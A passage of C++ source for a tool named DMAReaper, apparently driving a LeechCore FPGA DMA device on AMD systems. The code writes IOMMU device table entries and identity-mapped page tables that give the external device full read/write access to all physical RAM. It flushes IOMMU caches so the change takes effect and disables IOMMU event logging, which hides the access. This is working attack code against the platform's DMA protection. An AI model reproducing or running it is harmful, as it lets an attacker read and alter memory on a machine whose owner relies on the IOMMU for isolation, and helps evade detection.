    uint64_t newTailOffset = tailOffset + 16;
    if (newTailOffset >= cmdBufLen) {
        newTailOffset = 0;
    }

    if (newTailOffset == headOffset) {
        LogVerbose("[-] Command buffer full\n");
        return false;
    }

    // Build INVALIDATE_IOMMU_PAGES command (invalidate entire domain)
    uint32_t cmd0 = 0;                                                 // +00: PASID=0 (GN=0, no guest translation)
    uint32_t cmd1 = (0x03u << 28) | ((uint32_t)domainId & 0xFFFFu);  // +04: opcode=0x03, DomainID[15:0]
    uint32_t cmd2 = 0xFFFFF000u | (1u << 1) | (1u << 0);             // +08: Addr[31:12]=all 1s, GN=0, PDE=1, S=1
    uint32_t cmd3 = 0xFFFFFFFFu;                                      // +0C: Addr[63:32]=all 1s

    LogVerbose("    cmd0=0x%08X cmd1=0x%08X cmd2=0x%08X cmd3=0x%08X\n", cmd0, cmd1, cmd2, cmd3);

    // Write command
    uint64_t cmdAddr = cmdBufBase + tailOffset;
    if (!WriteU32(cmdAddr + 0, cmd0) ||
        !WriteU32(cmdAddr + 4, cmd1) ||
        !WriteU32(cmdAddr + 8, cmd2) ||
        !WriteU32(cmdAddr + 12, cmd3)) {
        LogVerbose("[-] Failed to write IOTLB invalidate command\n");
        return false;
    }

    LogVerbose("    Command written at: 0x%016llX\n", cmdAddr);

    MemoryBarrier();

    // Update tail pointer
    uint64_t newTailReg = newTailOffset & 0x7FFF0ULL;
    if (!WriteU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_TAIL, newTailReg)) {
        LogVerbose("[-] Failed to update tail pointer\n");
        return false;
    }

    if (!poll) {
        LogVerbose("    Fire-and-forget mode (no poll)\n");
        return true;
    }

    // Poll head pointer to confirm command was fetched
    // Note: head==tail only confirms fetch, not execution completion.
    // For guaranteed synchronization, a COMPLETION_WAIT (01h) should follow.
    int timeout = 100;
    while (timeout > 0) {
        headReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::CMD_BUF_HEAD);
        headOffset = headReg & 0x7FFF0ULL;

        if (headOffset == newTailOffset) {
            LogVerbose("[+] IOTLB invalidate command fetched\n");
            return true;
        }

        Sleep(1);
        timeout--;
    }

    LogVerbose("[!] Timeout waiting for IOTLB invalidate fetch\n");
    return true;
}

//=============================================================================
// Page Table Construction
//=============================================================================

uint64_t DMAReaper::FindPageTableLocation(uint64_t deviceTableBase, uint64_t mmioBase) {
    // Place page tables within the BIOS-reserved IOMMU memory region
    //
    // Memory layout (within 2MB reserved region):
    //   deviceTableBase + 0x000000: Device Table (up to 1MB typically)
    //   deviceTableBase + 0x100000: Our page tables start here (+1MB)
    //   deviceTableBase + 0x200000: End of 2MB reserved region
    //
    // Why this is safe:
    // 1. BIOS typically reserves 2MB for IOMMU structures
    // 2. Device Table rarely exceeds 1MB (requires 32K+ devices)
    // 3. We place page tables at fixed +1MB offset, within reserved region
    // 4. OS marks this entire region as reserved, won't allocate from it

    LogVerbose("[*] Calculating page table location...\n");
    LogVerbose("    Device Table Base: 0x%016llX\n", deviceTableBase);

    // Log Device Table size for reference
    uint64_t deviceTableSize = GetDeviceTableSize(mmioBase);
    LogVerbose("    Device Table Size: 0x%llX bytes (%llu KB)\n", deviceTableSize, deviceTableSize / 1024);

    // Place page tables at fixed +1MB offset, with 4KB alignment
    uint64_t pageTableAddr = deviceTableBase + PAGE_TABLE_OFFSET;
    pageTableAddr = (pageTableAddr + 0xFFF) & ~0xFFFULL;  // Ensure 4KB aligned

    LogVerbose("    Page Table Location: 0x%016llX (+1MB from Device Table Base)\n", pageTableAddr);

    // Calculate required size for page tables
    // Structure: PML4 (4KB) + PDPT (4KB) + PD tables (4KB × numGB)
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) numGbToMap = 16;
    if (numGbToMap > 512) numGbToMap = 512;
    uint64_t requiredSize = (2 + numGbToMap) * 0x1000;  // PML4 + PDPT + PDs

    LogVerbose("    Required size: 0x%llX bytes (%d KB) for %d GB RAM\n",
               requiredSize, (int)(requiredSize / 1024), numGbToMap);

    // Verify page tables fit within 2MB reserved region (1MB to 2MB range)
    uint64_t endAddr = pageTableAddr + requiredSize;
    uint64_t maxAddr = deviceTableBase + RESERVED_REGION_SIZE;  // 2MB boundary
    if (endAddr > maxAddr) {
        LogVerbose("[-] ERROR: Page tables would exceed 2MB reserved region!\n");
        LogVerbose("    End address: 0x%016llX, Max: 0x%016llX\n", endAddr, maxAddr);
        return 0;
    }
    LogVerbose("    End address: 0x%016llX (within 2MB boundary)\n", endAddr);

    // Verify the region is accessible (in reserved memory)
    // Test read at start, middle, and end of the region
    uint8_t testBuf[8];

    LogVerbose("[*] Verifying page table region is accessible...\n");

    if (!ReadBytes(pageTableAddr, sizeof(testBuf), testBuf)) {
        LogVerbose("[-] Cannot read page table start address (0x%016llX)!\n", pageTableAddr);
        return 0;
    }
    LogVerbose("    Start address OK\n");

    uint64_t midAddr = pageTableAddr + requiredSize / 2;
    if (!ReadBytes(midAddr, sizeof(testBuf), testBuf)) {
        LogVerbose("[-] Cannot read page table middle address (0x%016llX)!\n", midAddr);
        return 0;
    }
    LogVerbose("    Middle address OK\n");

    uint64_t testEndAddr = pageTableAddr + requiredSize - 8;
    if (!ReadBytes(testEndAddr, sizeof(testBuf), testBuf)) {
        LogVerbose("[-] Cannot read page table end address (0x%016llX)!\n", testEndAddr);
        return 0;
    }
    LogVerbose("    End address OK\n");

    LogVerbose("[+] Page table region verified (0x%llX bytes readable)\n", requiredSize);
    return pageTableAddr;
}

uint64_t DMAReaper::BuildIdentityPageTables(uint64_t baseAddr) {
    // Validate RAM size configuration
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) {
        LogVerbose("[-] ERROR: RAM size not specified in config!\n");
        return 0;
    }
    if (numGbToMap > 512) numGbToMap = 512;  // Max 512GB (single PML4 entry)

    LogVerbose("[*] Building identity-mapped page tables at 0x%016llX\n", baseAddr);
    LogVerbose("    Target RAM size: %d GB\n", numGbToMap);

    const uint64_t PAGE_SIZE_4K = 0x1000;
    const uint64_t PAGE_SIZE_2M = 0x200000;

    // Calculate table addresses
    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_4K;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_4K);

    LogVerbose("    PML4:  0x%016llX\n", pml4Addr);
    LogVerbose("    PDPT:  0x%016llX\n", pdptAddr);
    LogVerbose("    PDs:   0x%016llX\n", pdBaseAddr);

    //-------------------------------------------------------------------------
    // Build PML4 (Level 4) - Single entry pointing to PDPT
    //-------------------------------------------------------------------------
    LogVerbose("[*] Writing PML4...\n");
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;

    // PML4[0]: points to PDPT, NextLevel=3, Read+Write
    pml4Entries[0] = (pdptAddr & ADDR_MASK_4K) | NEXT_LEVEL_PDPT | IOMMU_RW | IOMMU_PR;

    LogVerbose("    PML4[0] = 0x%016llX\n", pml4Entries[0]);

    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        LogVerbose("[-] Failed to write PML4\n");
        return 0;
    }

    //-------------------------------------------------------------------------
    // Build PDPT (Level 3) - One entry per GB, each points to a PD
    //-------------------------------------------------------------------------
    LogVerbose("[*] Writing PDPT (%d entries)...\n", numGbToMap);
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;

    for (int i = 0; i < numGbToMap; i++) {
        uint64_t pdAddr = pdBaseAddr + (i * PAGE_SIZE_4K);
        // PDPT[i]: points to PD[i], NextLevel=2, Read+Write
        pdptEntries[i] = (pdAddr & ADDR_MASK_4K) | NEXT_LEVEL_PD | IOMMU_RW | IOMMU_PR;
    }

    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        LogVerbose("[-] Failed to write PDPT\n");
        return 0;
    }
    LogVerbose("    PDPT entries written: %d\n", numGbToMap);

    //-------------------------------------------------------------------------
    // Build PD tables (Level 2) - 512 entries per table, each maps 2MB
    //-------------------------------------------------------------------------
    LogVerbose("[*] Writing %d PD tables...\n", numGbToMap);

    for (int pdIndex = 0; pdIndex < numGbToMap; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;

        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * PAGE_SIZE_2M;
            // PD entry: 2MB leaf page, Read+Write
            pdEntries[i] = (physAddr & ADDR_MASK_2M) | IOMMU_LARGE_PAGE | IOMMU_RW | IOMMU_PR;
        }

        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_4K), 0x1000, pd)) {
            LogVerbose("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }

        // Log progress every 16GB
        if ((pdIndex + 1) % 16 == 0) {
            LogVerbose("    Progress: %d/%d GB\n", pdIndex + 1, numGbToMap);
        }
    }

    //-------------------------------------------------------------------------
    // Verify page tables by reading back critical entries
    //-------------------------------------------------------------------------
    LogVerbose("[*] Verifying page tables (read-back)...\n");

    // Verify PML4[0]
    uint8_t pml4Verify[0x1000] = {0};
    if (!ReadBytes(pml4Addr, 0x1000, pml4Verify)) {
        LogVerbose("[-] Failed to read back PML4\n");
        return 0;
    }
    uint64_t* pml4Check = (uint64_t*)pml4Verify;
    if (pml4Check[0] != pml4Entries[0]) {
        LogVerbose("[-] PML4[0] read-back mismatch!\n");
        LogVerbose("    Written: 0x%016llX\n", pml4Entries[0]);
        LogVerbose("    Read:    0x%016llX\n", pml4Check[0]);
        return 0;
    }
    LogVerbose("    PML4 verified\n");

    // Verify PDPT[0]
    uint8_t pdptVerify[0x1000] = {0};
    if (!ReadBytes(pdptAddr, 0x1000, pdptVerify)) {
        LogVerbose("[-] Failed to read back PDPT\n");
        return 0;
    }
    uint64_t* pdptCheck = (uint64_t*)pdptVerify;
    if (pdptCheck[0] != pdptEntries[0]) {
        LogVerbose("[-] PDPT[0] read-back mismatch!\n");
        LogVerbose("    Written: 0x%016llX\n", pdptEntries[0]);
        LogVerbose("    Read:    0x%016llX\n", pdptCheck[0]);
        return 0;
    }
    LogVerbose("    PDPT verified\n");

    // Verify PD[0][0] (first 2MB page mapping physical 0x0)
    uint8_t pd0Verify[0x1000] = {0};
    if (!ReadBytes(pdBaseAddr, 0x1000, pd0Verify)) {
        LogVerbose("[-] Failed to read back PD[0]\n");
        return 0;
    }
    uint64_t* pd0Check = (uint64_t*)pd0Verify;
    uint64_t expectedPd0 = IOMMU_LARGE_PAGE | IOMMU_RW | IOMMU_PR;  // Physical 0x0
    if (pd0Check[0] != expectedPd0) {
        LogVerbose("[-] PD[0][0] read-back mismatch!\n");
        LogVerbose("    Expected: 0x%016llX\n", expectedPd0);
        LogVerbose("    Read:     0x%016llX\n", pd0Check[0]);
        return 0;
    }
    LogVerbose("    PD[0] verified\n");

    // Summary
    int totalPages = 2 + numGbToMap;
    LogVerbose("[+] Page tables built and verified successfully\n");
    LogVerbose("    Total: %d pages (%d KB)\n", totalPages, totalPages * 4);
    LogVerbose("    Mapped: %d GB\n", numGbToMap);

    return pml4Addr;
}

//=============================================================================
// Verification Helpers
//=============================================================================

bool DMAReaper::VerifyPageTables(uint64_t pageTableRoot, int numGbToMap) {
    LogVerbose("[*] Verifying page tables...\n");

    // Calculate expected addresses
    uint64_t pdptAddr = pageTableRoot + 0x1000;
    uint64_t pdBaseAddr = pageTableRoot + 0x2000;

    // Verify PML4
    uint8_t pml4Data[0x1000] = {0};
    if (!ReadBytes(pageTableRoot, 0x1000, pml4Data)) {
        LogVerbose("[-] Failed to read PML4\n");
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4Data;
    uint64_t expectedPml4 = (pdptAddr & ADDR_MASK_4K) | NEXT_LEVEL_PDPT | IOMMU_RW | IOMMU_PR;

    if (pml4Entries[0] != expectedPml4) {
        LogVerbose("[-] PML4[0] mismatch: 0x%016llX (expected 0x%016llX)\n",
                  pml4Entries[0], expectedPml4);
        return false;
    }
    LogVerbose("    PML4[0] OK\n");

    // Verify PDPT
    uint8_t pdptData[0x1000] = {0};
    if (!ReadBytes(pdptAddr, 0x1000, pdptData)) {
        LogVerbose("[-] Failed to read PDPT\n");
        return false;
    }

    uint64_t* pdptEntries = (uint64_t*)pdptData;
    int validPdptEntries = 0;
    for (int i = 0; i < 512 && pdptEntries[i] != 0; i++) {
        if (pdptEntries[i] & IOMMU_PR) validPdptEntries++;
    }

    if (validPdptEntries < numGbToMap) {
        LogVerbose("[-] PDPT has only %d entries (need %d)\n", validPdptEntries, numGbToMap);
        return false;
    }
    LogVerbose("    PDPT OK (%d entries)\n", validPdptEntries);

    // Verify first PD entry
    uint8_t pd0Data[0x1000] = {0};
    if (!ReadBytes(pdBaseAddr, 0x1000, pd0Data)) {
        LogVerbose("[-] Failed to read PD[0]\n");
        return false;
    }

    uint64_t* pd0Entries = (uint64_t*)pd0Data;
    uint64_t expectedPd0 = IOMMU_LARGE_PAGE | IOMMU_RW | IOMMU_PR;  // Maps physical 0x0

    if (pd0Entries[0] != expectedPd0) {
        LogVerbose("[-] PD[0][0] mismatch: 0x%016llX (expected 0x%016llX)\n",
                  pd0Entries[0], expectedPd0);
        return false;
    }
    LogVerbose("    PD[0][0] OK (maps 0x0)\n");

    LogVerbose("[+] Page table verification passed\n");
    return true;
}

bool DMAReaper::VerifyDte(uint64_t deviceTableBase, uint16_t deviceId, uint64_t expectedRoot) {
    AMD_DEVICE_TABLE_ENTRY dte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
        LogVerbose("[-] Failed to read DTE\n");
        return false;
    }

    bool valid = (dte.qword0 & DTE_V) != 0;
    bool tv = (dte.qword0 & DTE_TV) != 0;
    int mode = (dte.qword0 >> DTE_MODE_SHIFT) & 0x7;
    uint64_t root = dte.qword0 & ADDR_MASK_4K;
    bool ir = (dte.qword0 & DTE_IR) != 0;
    bool iw = (dte.qword0 & DTE_IW) != 0;

    LogVerbose("    DTE: V=%d, TV=%d, Mode=%d, IR=%d, IW=%d\n", valid, tv, mode, ir, iw);
    LogVerbose("    Root: 0x%016llX (expected: 0x%016llX)\n", root, expectedRoot);

    if (!valid || !tv || mode != 4 || !ir || !iw || root != expectedRoot) {
        LogVerbose("[-] DTE verification failed\n");
        return false;
    }

    LogVerbose("[+] DTE verification passed\n");
    return true;
}

//=============================================================================
// Check If Already Configured
//=============================================================================

bool DMAReaper::IsAlreadyConfigured(uint64_t deviceTableBase, uint16_t deviceId, uint64_t mmioBase) {
    LogVerbose("[*] Checking if already configured...\n");

    // Read current DTE
    AMD_DEVICE_TABLE_ENTRY dte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, dte)) {
        LogVerbose("    Cannot read DTE\n");
        return false;
    }

    // Check DTE fields
    bool valid = (dte.qword0 & DTE_V) != 0;
    bool tv = (dte.qword0 & DTE_TV) != 0;
    int mode = (dte.qword0 >> DTE_MODE_SHIFT) & 0x7;
    uint64_t root = dte.qword0 & ADDR_MASK_4K;
    bool ir = (dte.qword0 & DTE_IR) != 0;
    bool iw = (dte.qword0 & DTE_IW) != 0;

    LogVerbose("    Current DTE: V=%d, TV=%d, Mode=%d, IR=%d, IW=%d\n",
              valid, tv, mode, ir, iw);
    LogVerbose("    Root: 0x%016llX\n", root);

    // Expected configuration
    uint64_t expectedRoot = FindPageTableLocation(deviceTableBase, mmioBase);

    if (!valid || !tv || mode != 4 || !ir || !iw || root != expectedRoot) {
        LogVerbose("    Not configured yet\n");
        return false;
    }

    // Verify page tables
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap > 512) numGbToMap = 512;

    if (!VerifyPageTables(root, numGbToMap)) {
        LogVerbose("    Page tables invalid\n");
        return false;
    }

    LogVerbose("[+] Already configured correctly\n");
    return true;
}

//=============================================================================
// Preemptive Protection (Main Entry Point)
//=============================================================================

bool DMAReaper::PreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    LogUI("[*] 正在应用...\n");
    LogVerbose("\n============================================================\n");
    LogVerbose("  IOMMU Configuration\n");
    LogVerbose("============================================================\n");
    LogVerbose("  MMIO Base: 0x%016llX\n", mmioBase);
    LogVerbose("  Device ID: 0x%04X (Bus %d, Dev %d, Func %d)\n",
              deviceId,
              (deviceId >> 8) & 0xFF,
              (deviceId >> 3) & 0x1F,
              deviceId & 0x07);
    LogVerbose("  RAM Size:  %llu GB\n", m_config.ramSizeGB);
    LogVerbose("============================================================\n\n");

    //-------------------------------------------------------------------------
    // Step 1: Get Device Table Base
    //-------------------------------------------------------------------------
    LogVerbose("[*] Step 1: Locating Device Table...\n");
    uint64_t deviceTableBase = GetDeviceTableBase(mmioBase);
    if (deviceTableBase == 0) {
        LogUI("[-] 定位失败\n");
        return false;
    }
    LogVerbose("    Device Table Base: 0x%016llX\n\n", deviceTableBase);

    //-------------------------------------------------------------------------
    // Step 2: Check if already configured
    //-------------------------------------------------------------------------
    LogVerbose("[*] Step 2: Checking current state...\n");
    if (IsAlreadyConfigured(deviceTableBase, deviceId, mmioBase)) {
        LogUI("[+] 设备已配置!\n");
        return true;
    }
    LogVerbose("\n");

    //-------------------------------------------------------------------------
    // Step 3: Find page table location
    //-------------------------------------------------------------------------
    LogVerbose("[*] Step 3: Finding page table location...\n");
    uint64_t tableMemory = FindPageTableLocation(deviceTableBase, mmioBase);
    if (tableMemory == 0) {
        LogVerbose("[-] Failed to find page table location\n");
        return false;
    }
    LogVerbose("\n");

    //-------------------------------------------------------------------------
    // Step 4: Build page tables
    //-------------------------------------------------------------------------
    LogUI("[*] 正在构建...\n");
    LogVerbose("[*] Step 4: Building identity page tables...\n");
    uint64_t pageTableRoot = BuildIdentityPageTables(tableMemory);
    if (pageTableRoot == 0) {
        LogUI("[-] 构建失败\n");
        return false;
    }
    LogVerbose("\n");

    //-------------------------------------------------------------------------
    // Step 5: Create and write DTE
    //-------------------------------------------------------------------------
    LogUI("[*] 正在配置...\n");
    LogVerbose("[*] Step 5: Creating DTE...\n");

    // Read current DTE for qword1/qword2 preservation
    AMD_DEVICE_TABLE_ENTRY currentDte;
    ReadDeviceTableEntry(deviceTableBase, deviceId, currentDte);

    // Build new DTE per AMD IOMMU Specification
    //
    // qword0: [62]=IW, [61]=IR, [51:12]=PageTableRoot, [11:9]=Mode, [1]=TV, [0]=V
    // qword1: [17]=SE, [16]=I, [15:0]=DomainID
    //
    AMD_DEVICE_TABLE_ENTRY newDte;
    newDte.qword0 = DTE_IW | DTE_IR |                    // Read+Write permission
                    (pageTableRoot & ADDR_MASK_4K) |     // Page table root pointer
                    DTE_MODE_4LEVEL |                    // 4-level paging (Mode=4)
                    DTE_TV | DTE_V;                      // Translation valid, Entry valid

    // qword1: Use existing if valid, otherwise set Domain ID = 1, enable IOTLB
    if (currentDte.qword1 != 0) {
        newDte.qword1 = currentDte.qword1;
    } else {
        // Domain ID = 1 (bits [15:0]), I = 1 (enable IOTLB caching)
        newDte.qword1 = (1ULL << DTE_DOMID_SHIFT) | DTE_I;
    }

    newDte.qword2 = currentDte.qword2;  // Preserve interrupt remapping settings
    newDte.qword3 = 0;                   // Reserved

    LogVerbose("    New DTE qword0: 0x%016llX\n", newDte.qword0);
    LogVerbose("    New DTE qword1: 0x%016llX\n", newDte.qword1);

    // Write DTE and verify
    LogVerbose("[*] Step 6: Writing DTE...\n");

    if (!WriteDeviceTableEntry(deviceTableBase, deviceId, newDte)) {
        LogUI("[-] 写入失败\n");
        return false;
    }

    Sleep(10);  // Allow write to complete

    // Read back and verify
    AMD_DEVICE_TABLE_ENTRY readBackDte;
    if (!ReadDeviceTableEntry(deviceTableBase, deviceId, readBackDte)) {
        LogUI("[-] 回读失败\n");
        return false;
    }

    // Verify qword0 matches (most critical)
    if (readBackDte.qword0 != newDte.qword0) {
        LogVerbose("[-] DTE read-back mismatch!\n");
        LogVerbose("    Expected: 0x%016llX\n", newDte.qword0);
        LogVerbose("    Got:      0x%016llX\n", readBackDte.qword0);
        LogUI("[-] 验证失败\n");
        return false;
    }

    LogVerbose("    DTE written and verified\n\n");

    // Invalidate DTE cache so IOMMU re-reads the new identity-mapped entry
    // This is safe here because we're GRANTING full access (not blocking)
    LogVerbose("[*] Step 6b: Invalidating DTE cache for DeviceID 0x%04X...\n", deviceId);
    InvalidateDeviceTableEntry(mmioBase, deviceId);

    // Flush IOTLB so IOMMU discards stale translations
    uint16_t domainId = (uint16_t)(newDte.qword1 & 0xFFFF);
    if (domainId != 0) {
        LogVerbose("[*] Step 6c: Invalidating IOTLB for DomainID 0x%04X...\n", domainId);
        InvalidateIotlbPages(mmioBase, domainId);
    }

    Sleep(50);
    LogVerbose("\n");

    //-------------------------------------------------------------------------
    // Step 7: Verify
    //-------------------------------------------------------------------------
    LogVerbose("[*] Step 7: Verifying...\n");

    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap > 512) numGbToMap = 512;

    bool dteOk = VerifyDte(deviceTableBase, deviceId, pageTableRoot);
    bool ptOk = VerifyPageTables(pageTableRoot, numGbToMap);

    LogVerbose("\n============================================================\n");
    LogVerbose("  Result\n");
    LogVerbose("============================================================\n");
    LogVerbose("  DTE Verified:         %s\n", dteOk ? "YES" : "NO");
    LogVerbose("  Page Tables Verified: %s\n", ptOk ? "YES" : "NO");
    LogVerbose("  Page Table Root:      0x%016llX\n", pageTableRoot);
    LogVerbose("============================================================\n\n");

    if (dteOk && ptOk) {
        LogUI("[+] 应用成功!\n");
        return true;
    } else {
        LogUI("[-] 验证失败\n");
        return false;
    }
}

//=============================================================================
// FPGA Device ID Query (USB-only, no DMA)
//=============================================================================

bool DMAReaper::TryGetFpgaDeviceId(uint16_t* outDeviceId) {
    if (!m_hLC || !outDeviceId) return false;
    QWORD val = 0;
    if (LcGetOption(m_hLC, LC_OPT_FPGA_DEVICE_ID, &val) && val != 0) {
        *outDeviceId = (uint16_t)val;
        return true;
    }
    return false;
}

//=============================================================================
// Auto-Detect DMA Device
//=============================================================================

// SEH-protected DMA read for auto-detect crash prevention.
// __try/__except cannot be used in functions with C++ objects (e.g. AMD_DEVICE_TABLE_ENTRY),
// so this is a separate plain-C helper. Catches hardware exceptions from LeechCore
// when the IOMMU blocks DMA and the FPGA returns an error.
static bool SafeDmaRead(HANDLE hLC, uint64_t addr, DWORD size, uint8_t* buffer) {
    __try {
        return LcRead(hLC, addr, size, buffer) != 0;
    } __except(EXCEPTION_EXECUTE_HANDLER) {
        return false;
    }
}

//=============================================================================
// Event Log Operations
//=============================================================================

const char* DMAReaper::GetEventTypeName(uint8_t eventType) {
    switch (eventType) {
        case AMD_IOMMU_EVENT::ILLEGAL_DEV_TABLE_ENTRY:  return "ILLEGAL_DEV_TABLE_ENTRY";
        case AMD_IOMMU_EVENT::IO_PAGE_FAULT:            return "IO_PAGE_FAULT";
        case AMD_IOMMU_EVENT::DEV_TAB_HARDWARE_ERROR:   return "DEV_TAB_HARDWARE_ERROR";
        case AMD_IOMMU_EVENT::PAGE_TAB_HARDWARE_ERROR:  return "PAGE_TAB_HARDWARE_ERROR";
        case AMD_IOMMU_EVENT::ILLEGAL_COMMAND_ERROR:    return "ILLEGAL_COMMAND_ERROR";
        case AMD_IOMMU_EVENT::COMMAND_HARDWARE_ERROR:   return "COMMAND_HARDWARE_ERROR";
        case AMD_IOMMU_EVENT::IOTLB_INV_TIMEOUT:        return "IOTLB_INV_TIMEOUT";
        case AMD_IOMMU_EVENT::INVALID_DEVICE_REQUEST:   return "INVALID_DEVICE_REQUEST";
        case AMD_IOMMU_EVENT::INVALID_PPR_REQUEST:      return "INVALID_PPR_REQUEST";
        case AMD_IOMMU_EVENT::EVENT_COUNTER_ZERO:       return "EVENT_COUNTER_ZERO";
        default:                                         return "UNKNOWN_EVENT";
    }
}

bool DMAReaper::ReadEventLogEntries(uint64_t mmioBase, std::vector<AMD_EVENT_LOG_ENTRY>& entries, uint32_t maxEntries) {
    entries.clear();

    // Read Event Log Base Address Register (MMIO offset 0x10, 64-bit)
    // Per AMD IOMMU spec: bits [51:12] = EventBase (4KB aligned), bits [59:56] = EventLen
    uint64_t eventLogReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_BASE_LOW);
    uint64_t eventLogBase = eventLogReg & 0x000FFFFFFFFFF000ULL;  // bits [51:12]
    uint32_t eventLen = (uint32_t)((eventLogReg >> 56) & 0x0F);   // bits [59:56]

    // EventLen encoding: 8-15 are valid (8 = 256 entries, 15 = 32768 entries)
    // Each entry is 16 bytes
    if (eventLen < 8 || eventLogBase == 0) {
        LogVerbose("[-] Event log not configured (EventLen=%u, Base=0x%llX)\n", eventLen, eventLogBase);
        return false;
    }

    uint64_t entryCount = 1ULL << eventLen;
    uint64_t eventLogSize = entryCount * 16;

    LogVerbose("[*] Event Log: Base=0x%016llX, EventLen=%u, Entries=%llu\n",
               eventLogBase, eventLen, entryCount);

    // Read head and tail pointers
    // Bits [18:4] contain offset from base (16-byte aligned)
    uint64_t headReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_HEAD);
    uint64_t tailReg = ReadU64(mmioBase + AMD_IOMMU_MMIO::EVENT_LOG_TAIL);
    uint64_t headOffset = headReg & 0x7FFF0ULL;
    uint64_t tailOffset = tailReg & 0x7FFF0ULL;

    LogVerbose("    Head Offset: 0x%llX, Tail Offset: 0x%llX\n", headOffset, tailOffset);

    // Calculate number of entries to read
    // Head = next entry software will read, Tail = next entry IOMMU will write
    // If head == tail, log is empty or we've read all entries
    uint64_t numEntries = 0;
    if (tailOffset >= headOffset) {
        numEntries = (tailOffset - headOffset) / 16;
    } else {
        numEntries = (eventLogSize - headOffset + tailOffset) / 16;
    }

    if (numEntries == 0) {
        LogVerbose("    Event log is empty\n");
        return true;  // Success, just no entries
    }

    if (numEntries > maxEntries) {
        LogVerbose("    Limiting read to %u entries (available: %llu)\n", maxEntries, numEntries);
        numEntries = maxEntries;
    }

    // Read entries from head to tail (or maxEntries)
    uint64_t currentOffset = headOffset;
    for (uint64_t i = 0; i < numEntries; i++) {
        AMD_EVENT_LOG_ENTRY entry;
        uint64_t entryAddr = eventLogBase + currentOffset;

        if (!ReadBytes(entryAddr, sizeof(entry), (uint8_t*)&entry)) {
            LogVerbose("[-] Failed to read event at offset 0x%llX\n", currentOffset);
            break;
        }

        entries.push_back(entry);

        // Advance to next entry (wrap around)
        currentOffset += 16;
        if (currentOffset >= eventLogSize) {
            currentOffset = 0;
        }
    }

    LogVerbose("[+] Read %zu event log entries\n", entries.size());
    return true;
}

//=============================================================================
// Event Log Control
//=============================================================================

bool DMAReaper::DisableEventLog(uint64_t mmioBase) {
    // Read current control register value
    uint32_t controlReg;
    try {
        controlReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::CONTROL);
    } catch (...) {
        LogVerbose("[-] Failed to read IOMMU control register\n");
        return false;
    }

    LogVerbose("[*] Current Control Register: 0x%08X\n", controlReg);
    LogVerbose("    EventLogEn: %d, EventIntEn: %d\n",
               (controlReg & AMD_IOMMU_MMIO::CTRL::EventLogEn) ? 1 : 0,
               (controlReg & AMD_IOMMU_MMIO::CTRL::EventIntEn) ? 1 : 0);

    // Check if already disabled
    if (!(controlReg & AMD_IOMMU_MMIO::CTRL::EventLogEn) &&
        !(controlReg & AMD_IOMMU_MMIO::CTRL::EventIntEn)) {
        LogVerbose("[*] Event logging already disabled\n");
        return true;
    }

    // Per AMD IOMMU Spec 48882: First disable interrupts, then disable logging
    // Step 1: Clear EventIntEn first to stop interrupts
    uint32_t newControlReg = controlReg & ~AMD_IOMMU_MMIO::CTRL::EventIntEn;
    if (!WriteU32(mmioBase + AMD_IOMMU_MMIO::CONTROL, newControlReg)) {
        LogVerbose("[-] Failed to clear EventIntEn\n");
        return false;
    }

    // Step 2: Clear EventLogEn to stop event logging
    newControlReg &= ~AMD_IOMMU_MMIO::CTRL::EventLogEn;
    LogVerbose("[*] Writing new Control Register: 0x%08X\n", newControlReg);

    if (!WriteU32(mmioBase + AMD_IOMMU_MMIO::CONTROL, newControlReg)) {
        LogVerbose("[-] Failed to write IOMMU control register\n");
        return false;
    }

    // Step 3: Poll STATUS.EventLogRun until it reads 0
    // Per spec: must wait for EventLogRun=0 before event log is fully stopped
    const int MAX_POLL_ATTEMPTS = 100;
    for (int i = 0; i < MAX_POLL_ATTEMPTS; i++) {
        try {
            uint32_t statusReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::STATUS);
            if (!(statusReg & AMD_IOMMU_MMIO::STAT::EventLogRun)) {
                LogVerbose("[+] EventLogRun=0 after %d poll(s)\n", i + 1);
                break;
            }
            if (i == MAX_POLL_ATTEMPTS - 1) {
                LogVerbose("[-] Warning: EventLogRun still 1 after %d polls\n", MAX_POLL_ATTEMPTS);
            }
        } catch (...) {
            LogVerbose("[-] Failed to read STATUS register during poll\n");
            break;
        }
        Sleep(1);
    }

    // Verify the control register change took effect
    try {
        uint32_t verifyReg = ReadU32(mmioBase + AMD_IOMMU_MMIO::CONTROL);
        if ((verifyReg & AMD_IOMMU_MMIO::CTRL::EventLogEn) ||
            (verifyReg & AMD_IOMMU_MMIO::CTRL::EventIntEn)) {
            LogVerbose("[-] Warning: Control register verification failed (read back: 0x%08X)\n", verifyReg);
            return false;
        }
        LogVerbose("[+] Event logging disabled successfully (verified: 0x%08X)\n", verifyReg);
    } catch (...) {
        LogVerbose("[-] Failed to verify control register write\n");
        return false;
    }

    return true;
}

//=============================================================================
// Comprehensive Diagnostics
//=============================================================================

DMAReaper::DiagnosticResult DMAReaper::RunDiagnostics(uint64_t mmioBase, uint16_t deviceId) {
    DiagnosticResult result;

    LogUI("\n");
    LogUI("============================================================\n");
    LogUI("  诊断开始\n");
